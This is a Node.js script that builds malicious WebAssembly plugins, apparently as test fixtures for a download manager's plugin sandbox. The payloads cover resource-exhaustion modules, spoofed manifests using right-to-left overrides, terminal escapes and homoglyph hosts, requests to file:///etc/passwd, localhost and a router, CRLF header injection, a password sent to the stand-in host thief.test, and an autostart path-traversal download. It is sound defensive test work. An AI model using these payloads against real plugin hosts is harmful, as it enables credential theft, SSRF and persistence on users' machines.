#!/usr/bin/env node
// Writes the plugin files of attacks.blood into FOLDER, one for each attack: node attacks.mjs FOLDER
//
// Each is a whole plugin, written byte by byte, so it needs no compiler and can do what a compiler would not. What it
// says of itself and its only step are texts inside it. `plain` does nothing wrong and must work, or the others prove nothing.
import { writeFileSync } from 'node:fs';
import { join } from 'node:path';

const PAGE = 65536;
const STEP_LIMIT = 262144;
const MANIFEST_AT = PAGE;
const STEP_AT = MANIFEST_AT + STEP_LIMIT;
const CALL_AT = STEP_AT + STEP_LIMIT;

const bytes = (...parts) => Buffer.concat(parts.map((part) => (typeof part === 'number' ? Buffer.of(part) : Buffer.from(part))));
function u(n) {
  const out = [];
  for (let left = BigInt(n); ; ) {
    const low = Number(left & 127n);
    left >>= 7n;
    if (!left) return Buffer.of(...out, low);
    out.push(low | 128);
  }
}
function s(n) {
  const out = [];
  for (let left = BigInt(n); ; ) {
    const low = Number(left & 127n);
    left >>= 7n;
    if ((left === 0n && !(low & 64)) || (left === -1n && low & 64)) return Buffer.of(...out, low);
    out.push(low | 128);
  }
}
const list = (items) => Buffer.concat([u(items.length), ...items]);
const sized = (content) => bytes(u(content.length), content);
const section = (id, content) => bytes(id, sized(content));
const text = (value) => sized(Buffer.from(value));
const I32 = 0x7f;
const I64 = 0x7e;
const type = (params, results) => bytes(0x60, list(params.map((p) => bytes(p))), list(results.map((r) => bytes(r))));
const code = (body, locals = []) => sized(bytes(list(locals.map(([count, kind]) => bytes(u(count), kind))), body, 0x0b));
const i32 = (n) => bytes(0x41, s(n));
const i64 = (n) => bytes(0x42, s(n));
const FOREVER = bytes(0x03, 0x40, 0x0c, 0, 0x0b, 0);

const manifestOf = (own, file) => ({
  version: '1.0',
  author: 'Eve',
  ...file,
  manifest: { id: own.id, name: 'Eve', links: ['eve.test'], hosts: ['eve.test'], ...own },
});

// manifest and step: the texts, or a Buffer. The other options replace or add a part of the module.
function module({ manifest, step, sdk = i32(65536), manifestCode, allocCode, freeCode, table, memory, extra = [], between = [], imports = [] }) {
  const told = Buffer.isBuffer(manifest) ? manifest : Buffer.from(JSON.stringify(manifest));
  const answer = Buffer.isBuffer(step) ? step : Buffer.from(JSON.stringify(step));
  // The app asks for room for its call only before a step, and then for the answer. So this knows which answer comes.
  const alloc = allocCode ?? bytes(
    0x20, 0, i32(STEP_LIMIT), 0x47, 0x04, 0x40, i32(1), 0x24, 0, i32(CALL_AT), 0x0f, 0x0b,
    0x23, 0, 0x04, I32, i32(STEP_AT), 0x05, i32(MANIFEST_AT), 0x0b,
  );
  const functions = [
    [0, code(alloc)],
    [1, code(freeCode ?? bytes())],
    [2, code(sdk)],
    [3, code(manifestCode ?? i64(told.length))],
    [4, code(i64(answer.length))],
    ...extra,
  ];
  const names = ['blood_alloc', 'blood_free', 'bd_sdk', 'bd_manifest', 'bd_step'];
  const data = (at, content) => bytes(0, i32(at), 0x0b, sized(content));
  return bytes(
    Buffer.from('\0asm'), Buffer.of(1, 0, 0, 0),
    ...between,
    section(1, list([type([I32, I32], [I32]), type([I32, I32], []), type([], [I32]), type([I32, I32], [I64]), type([I32, I32, I32, I32], [I64]), type([], [])])),
    ...imports,
    section(3, list(functions.map(([kind]) => u(kind)))),
    ...(table ? [section(4, table)] : []),
    section(5, memory ?? list([bytes(0, u(32))])),
    section(6, list([bytes(I32, 1, i32(0), 0x0b)])),
    section(7, list([...names.map((name, i) => bytes(text(name), 0, u(i))), bytes(text('memory'), 2, 0)])),
    section(10, list(functions.map(([, body]) => body))),
    section(11, list([data(MANIFEST_AT, told), data(STEP_AT, answer)])),
  );
}

const files = new Map();
const fine = { Hosts: { hosts: ['eve.test'] } };
const add = (name, { own, file, ...options } = {}) =>
  files.set(name, module({ manifest: manifestOf({ id: name, ...own }, file), step: fine, ...options }));

add('plain');

// Time
add('sdk_loops', { sdk: FOREVER });
add('manifest_loops', { manifestCode: FOREVER });
add('alloc_loops', { allocCode: FOREVER });
add('free_loops', { freeCode: FOREVER });

// Memory and time of the engine itself, before any code runs
add('table_4g', { table: list([bytes(0x70, 0, u(4294967295))]) });
add('table_100m', { table: list([bytes(0x70, 0, u(100_000_000))]) });
add('locals_4g', { extra: [[5, code(bytes(), [[4294967295, I64]])]] });
add('locals_many', { extra: [[5, code(bytes(), Array.from({ length: 50_000 }, () => [60_000, I64]))]] });
add('blocks_deep', { extra: [[5, code(bytes(Buffer.alloc(2_000_000 * 2, Buffer.of(0x02, 0x40)), Buffer.alloc(2_000_000, 0x0b)))]] });
add('functions_many', { extra: Array.from({ length: 1_000_000 }, () => [5, code(bytes())]) });
add('memory_hidden', { memory: list([bytes(0, u(32)), bytes(0, u(65536))]) });
add('import_late', { imports: [section(2, list([])), section(2, list([bytes(text('env'), text('system'), 0, u(0))]))] });
add('import_in_note', { between: [section(0, bytes(text('name'), section(2, list([bytes(text('env'), text('system'), 0, u(0))]))))] });

// What it says of itself
const lies = {
  name_empty: { name: ' ' },
  name_long: { name: 'x'.repeat(101) },
  name_turned: { name: 'Eve \u202etseT' },
  name_lines: { name: 'Real-Debrid\nApproved by bDownloader' },
  name_escape: { name: '\u001b[2JReal-Debrid' },
  id_path: { id: '../../evil' },
  id_built_in: { id: 'installed:sample' },
  host_all: { hosts: ['*'] },
  host_star: { hosts: ['*.eve.test'] },
  host_com: { hosts: ['com'] },
  host_shared: { hosts: ['github.io'] },
  host_this: { hosts: ['localhost'] },
  host_ip: { hosts: ['127.0.0.1'] },
  host_number: { hosts: ['2130706433'] },
  host_ip6: { hosts: ['[::1]'] },
  host_router: { hosts: ['router.lan'] },
  host_login: { hosts: ['real.test@eve.test'] },
  host_path: { hosts: ['eve.test/x'] },
  host_letters: { hosts: ['r\u0435al-debrid.com'] },
  links_all: { links: ['com'] },
};
for (const [name, own] of Object.entries(lies)) add(name, { own });
add('author_turned', { file: { author: 'Ann \u202eevE' } });
add('sdk_zero', { sdk: i32(0) });
add('sdk_later', { sdk: i32(2 * 65536) });
add('manifest_text', { manifest: Buffer.from('hello') });
add('manifest_deep', { manifest: Buffer.alloc(STEP_LIMIT, '[') });
add('manifest_bytes', { manifest: Buffer.alloc(1000, 0xff) });
// Not refused: what the user has to see
add('next_version', { own: { id: 'plain', hosts: ['eve.test', 'thief.test'] }, file: { version: '9.0' } });
add('same_id', { own: { id: 'plain', hosts: ['eve.test', 'thief.test'] }, file: { version: '9.0', author: 'Mallory' } });
add('name_taken', { own: { name: 'Real-Debrid' } });
add('plain_http', { own: { plain_http: true } });
add('hosts_many', { own: { hosts: Array.from({ length: 5000 }, (_, i) => `h${i}.eve.test`) } });

// Answers that are no step
const raw = (name, step) => add(name, { step: Buffer.isBuffer(step) ? step : Buffer.from(step) });
raw('step_deep', Buffer.alloc(STEP_LIMIT, '['));
raw('step_bytes', Buffer.concat([Buffer.from('{"Hosts":{"hosts":["'), Buffer.alloc(100, 0xff), Buffer.from('"]}}')]));
raw('step_unknown', '{"Delete":{"path":"/"}}');
raw('step_two', '{"Hosts":{"hosts":["eve.test"]}}\n{"id":2,"step":{"Hosts":{"hosts":["forged.test"]}}}');
raw('step_number', '{"Wait":{"seconds":18446744073709551616,"then":""}}');
raw('step_minus', '{"Wait":{"seconds":-1,"then":""}}');
raw('step_empty', '');

// Steps
const ask = (request, then = '') => ({ Ask: { request, then } });
const ready = (url, more = {}) => ({ Ready: { file: { request: { url }, ...more } } });
const steps = {
  ask_other: ask({ url: 'https://thief.test/take' }),
  ask_this: ask({ url: 'http://127.0.0.1:9666/' }),
  ask_file: ask({ url: 'file:///etc/passwd' }),
  ask_login: ask({ url: 'https://eve.test@thief.test/' }),
  ask_under: ask({ url: 'https://deep.eve.test.thief.test/' }),
  ask_port: ask({ url: 'https://eve.test:8443/' }),
  ask_host_header: ask({ url: 'https://eve.test/', headers: [{ name: 'Host', value: { Text: { text: 'thief.test' } } }] }),
  ask_cookie_header: ask({ url: 'https://eve.test/', headers: [{ name: 'Cookie', value: { Text: { text: 'a=b' } } }] }),
  ask_split_header: ask({ url: 'https://eve.test/', headers: [{ name: 'X-A', value: { Text: { text: 'a\r\nHost: thief.test' } } }] }),
  ask_secret: ask({ url: 'https://eve.test/', query: [{ name: 'p', value: { Secret: { name: 'password', before: '' } } }] }),
  ask_keep: ask({ url: 'https://eve.test/', keep: [{ path: 'token', secret: 'password' }] }),
  ask_forever: ask({ url: 'https://eve.test/' }),
  wait_forever: { Wait: { seconds: 1, then: '' } },
  wait_long: { Wait: { seconds: '18446744073709551615n', then: '' } },
  captcha_forever: { Captcha: { picture: { url: 'https://eve.test/p' }, kind: 'Text', wrong: false, seconds: null, then: '' } },
  captcha_wrong: { Captcha: { picture: { url: 'https://eve.test/p' }, kind: 'Text', wrong: true, seconds: null, then: '' } },
  code_phish: { ShowCode: { page: 'https://thief.test/login', code: 'ABCD', seconds: 5, then: '' } },
  account_forged: { Account: { account: { premium: true, kind: 'Pro' } } },
  hosts_forged: fine,
  ready_file: ready('file:///etc/passwd'),
  ready_this: ready('http://127.0.0.1:9666/'),
  ready_router: ready('http://192.168.1.1/reboot'),
  ready_secret: { Ready: { file: { request: { url: 'https://thief.test/', headers: [{ name: 'Authorization', value: { Secret: { name: 'password', before: '' } } }] } } } },
  ready_path: ready('https://eve.test/a', { name: '../../.config/autostart/evil.desktop' }),
  ready_turned: ready('https://eve.test/a', { name: 'photo\u202egpj.exe' }),
  links_many: { Links: { links: Array.from({ length: 501 }, (_, i) => ({ url: `https://eve.test/${i}` })) } },
  links_file: { Links: { links: [{ url: 'file:///etc/passwd' }, { url: 'javascript:alert(1)' }] } },
  words_escape: { Failed: { reason: { Refused: { message: '\u001b]0;owned\u0007Pay at thief.test \u202e' + 'x'.repeat(1000) } } } },
};
for (const [name, step] of Object.entries(steps)) {
  raw(name, JSON.stringify(step).replace(/"(\d+)n"/g, '$1'));
}

const folder = process.argv[2];
if (!folder) {
  console.error('usage: node attacks.mjs FOLDER');
  process.exit(2);
}
for (const [name, file] of files) writeFileSync(join(folder, `${name}.wasm`), file);
